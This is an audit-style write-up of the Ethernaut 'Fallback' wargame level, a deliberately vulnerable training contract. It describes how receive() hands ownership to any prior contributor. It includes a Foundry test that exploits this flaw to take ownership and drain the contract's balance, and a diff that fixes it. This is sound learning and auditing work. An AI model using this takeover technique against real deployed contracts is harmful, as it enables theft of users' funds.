# [H-1] `receive()` transfer ownership to any contributor letting an attacker drain the contract

**Level:** Ethernaut 01, Fallback

## Description `receive()` sets `owner = msg.sender` if the caller sends more than 0 wei and has any previous contribution. Both conditions are trivial to meet: call `contribute()` with a tiny amount, then send ETH directly to the contract. This bypasses the rule in `contribute()`, where a user must out-contribute the owner to take over.

## Impact Anyone can be the owner for a few wei and call `withdraw()` , stealing the entire contract balance   

## Proof of Concept
```solidity
    function testAttackerCanClaimOwnerShipAndDrainTheContract() public  {
        vm.prank(victim);
            fb.contribute{value: 0.0009 ether}();

        uint256 attackerBalanceBefore = attacker.balance;

        vm.startPrank(attacker);
        fb.contribute{value: 0.0009 ether}();
         (bool success, ) = address(fb).call{value: 0.0001 ether}("");
        require(success, "Send failed");
        uint256 contractBalanceBefore  = address(fb).balance;
            fb.withdraw();
        vm.stopPrank();

        uint256 attackerBalance = attacker.balance;

         assertEq(fb.owner(), attacker, "attacker should be owner");
         assertEq(address(fb).balance, 0, "Contract balance should be zero");
        assertEq(attackerBalance, attackerBalanceBefore + contractBalanceBefore -0.001 ether, "Attacker should have drained the contract");
        console2.log("Attacker balance after: ", attackerBalance);
    }
```

## Recommended Mitigation Remove the ownership change from `receive()`. Reciving ETH should nnever change who controls the contract.

```diff
 receive() external payable {
     require(msg.value > 0 && contributions[msg.sender] > 0);
-    owner = msg.sender;
+    contributions[msg.sender] += msg.value;
 }
```

## How I spotted it
`receive()` writes to `owner`, a privileged variable, with a much weaker check than `contribute()` uses.